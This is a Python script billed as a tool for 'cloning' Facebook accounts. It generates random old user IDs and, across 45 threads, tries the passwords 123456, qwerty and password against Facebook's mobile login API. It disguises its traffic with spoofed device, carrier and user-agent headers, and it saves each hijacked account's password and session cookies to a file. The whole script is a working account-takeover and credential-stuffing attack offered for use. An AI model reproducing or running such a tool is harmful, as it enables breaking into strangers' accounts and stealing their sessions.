import random, sys, uuid, time, requests, os
from concurrent.futures import ThreadPoolExecutor

oks, cps, loop = [], [], 0
K = "\033[1;33m";r = "\x1b[1;31m";g = "\x1b[1;32m";b = "\x1b[1;34m";p = "\x1b[1;35m";m = "\x1b[1;36m";w = "\x1b[1;37m"

# Operator MCC+MNC
OPERATOR_CODES = {
    "ID": [("51010", "51010"), ("51011", "51011"), ("51089", "51089")],        # Telkomsel, Indosat, Three
    "BD": [("47001", "47001"), ("47003", "47003"), ("47004", "47004")],        # Grameenphone, Banglalink, Robi
    "IN": [("40490", "40490"), ("405840", "405840"), ("40449", "40449")]       # Airtel, Jio, BSNL
}

# Locale per negara
LOCALE = {
    "ID": "id_ID",
    "BD": "bn_BD",
    "IN": "hi_IN"
}

# Device populer
DEVICES = {
    "ID": ["vivo 1904", "OPPO CPH2185", "Xiaomi Redmi Note 11"],
    "BD": ["Samsung SM-A125F", "Xiaomi Redmi 9A", "Realme RMX3231"],
    "IN": ["Redmi Note 10", "Realme RMX3085", "Samsung SM-M326B"]
}

def android_useragent(country="ID"):
    android_versions = ["10", "11", "12", "13"]
    chrome_versions = ["124.0.0.0", "125.0.6422.60", "126.0.6478.54"]
    device = random.choice(DEVICES.get(country, ["Pixel 6"]))
    return f"Mozilla/5.0 (Linux; Android {random.choice(android_versions)}; {device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{random.choice(chrome_versions)} Mobile Safari/537.36"

def windows():
    best_build = random.randint(2000, 6000)
    patch = random.randint(100, 200)
    version = random.choice(["10","11"])
    model = random.choice([
        "Safari 537.36",
        f"Safari 537.36 Edg/95.0.{best_build}.44",
        f"Safari 537.36 OPR/84.0.{best_build}.19",
        f"Safari 537.36 Avira/{patch}.0.0.0"
    ])
    return (f"Mozilla/5.0 (Windows NT {version}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{best_build}.{patch} {model}")


def login(uid):
    global loop, oks, cps
    session = requests.session()
    try:
        country = random.choice(["ID", "BD", "IN"])
        sys.stdout.write(
            f"\r[Try-{country}] {uid} [{loop}] [OK:{len(oks)} CP:{len(cps)}]"
        )
        sys.stdout.flush()
        ua = android_useragent(country);ua=windows()
        net_hni, sim_hni = random.choice(OPERATOR_CODES.get(country, OPERATOR_CODES["ID"]))
        conn_type = random.choice(["MOBILE.LTE", "MOBILE.HSPA", "MOBILE.HSPAP", "wifi"])
        conn_token = uuid.uuid4().hex
        for pw in ("123456", "qwerty", "password"):
            data = {
                "adid": str(uuid.uuid4()),
                "format": "json",
                "device_id": str(uuid.uuid4()),
                "cpl": "true",
                "family_device_id": str(uuid.uuid4()),
                "credentials_type": "device_based_login_password",
                "error_detail_type": "button_with_disabled",
                "source": "device_based_login",
                "email": str(uid),
                "password": str(pw),
                "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
                "generate_session_cookies": "1",
                "advertiser_id": str(uuid.uuid4()),
                "currently_logged_in_userid": "0",
                "locale": LOCALE.get(country, "en_US"),
                "client_country_code": country,
                "method": "auth.login",
                "fb_api_req_friendly_name": "authenticate",
                "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
                "api_key": "882a8490361da98702bf97a021ddc14d"
            }

            head = {
                "User-Agent": ua,
                "Content-Type": "application/x-www-form-urlencoded",
                "Host": "b-graph.facebook.com",
                "X-FB-Net-HNI": net_hni,
                "X-FB-SIM-HNI": sim_hni,
                "X-FB-Connection-Type": conn_type,
                "X-Tigon-Is-Retry": "False",
                "X-FB-HTTP-Engine": "Liger",
                "X-FB-Client-IP": "True",
                "X-FB-Server-Cluster": "True",
                "X-FB-Friendly-Name": "authenticate",
                "X-FB-Request-Analytics-Tags": "graphservice",
                "x-fb-session-id": f"nid={uuid.uuid4().hex};pid=Main;tid={random.randint(10,99)};nc=1;fc=0;bc=0;cid={uuid.uuid4().hex}",
                "x-fb-device-group": str(random.randint(2000,6000)),
                "x-fb-connection-token": conn_token,
                "Accept-Encoding": "gzip, deflate",
                "Connection": "keep-alive"
            }
            url = "https://b-graph.facebook.com/auth/login"
            res = session.post(url, data=data, headers=head, allow_redirects=False).json()
            if "session_key" in res:
                cookie = ";".join(
                    f"{i['name']}={i['value']}"
                    for i in res.get("session_cookies", [])
                )
                print(f"\r{w}OK : {g}{uid}{w}|{g}{pw}{w}|{K}{cookie}");print(f"{w}="*40)
                with open(f"/sdcard/STOK/{country}-OK.txt", "a") as f:
                    f.write(f"{uid}|{pw}|{cookie}\n")
                oks.append(uid)
                break
            elif "error" in res and "Please Confirm Email" in str(res):
                print(f"\r[CP-{country}] {uid} | {pw}")
                with open(f"/sdcard/STOK/{country}-CP.txt", "a") as f:
                    f.write(f"{uid}|{pw}\n")
                cps.append(uid)
                break
            else:
                continue
        loop += 1
    except Exception:
        time.sleep(30)

def main():
    os.system("clear")
    print(f"""{w}
  :####:    .####.       ###  
 :######:   ######      :###  
 ##    ##  :##  ##:    .####  
 ##    ##  ##:  :##    ##.##  
 ##    ##  ##    ##   :#: ##  
  ######   ## ## ##  .##  ##  
 .######.  ## ## ##  ##   ##  
 ##    ##  ##    ##  ######## 
 ##    ##  ##:  :##  ######## 
 ##    ##  :##  ##:       ##  
 :######:   ######        ##  
  :####:    .####.        ##  
    print("="*43)
    print(f"{w}Author : Fassa Firmansyah.\nCloning UID Facebook 2005-2009")
    print("="*43)
    print("1. Generate UID 2004")
    print("2. Generate UID 2005")
    print("3. Generate UID 2006")
    print("="*43)  
    choice = input("Pilih menu: ")
    if choice in ["0", "00"]:
        print(" Berhasil Logout")
        exit()
    try:
        limit = int(input("Limit Count: "))
    except ValueError:
        print("Limit harus angka!")
        return main()
    if choice in ["1", "01"]:
        uids = [random.choice(["1","2","3","4","5","6"])+str(random.randint(111111, 999999)) for _ in range(limit)]
    elif choice in ["2", "02"]:
        uids = [random.choice(["1","2","3","4","5","6"])+str(random.randint(1111111, 9999999)) for _ in range(limit)]
    elif choice in ["3", "03"]:
        uids = [random.choice(["100000","100001","100002"]) + str(random.randint(111111111, 999999999)) for _ in range(limit)]
    else:
        print("Pilihan tidak valid!")
        return main()
    print("="*43)
    with ThreadPoolExecutor(max_workers=45) as executor:
        for uid in uids:
            executor.submit(login, uid)

if __name__ == "__main__":
    main()
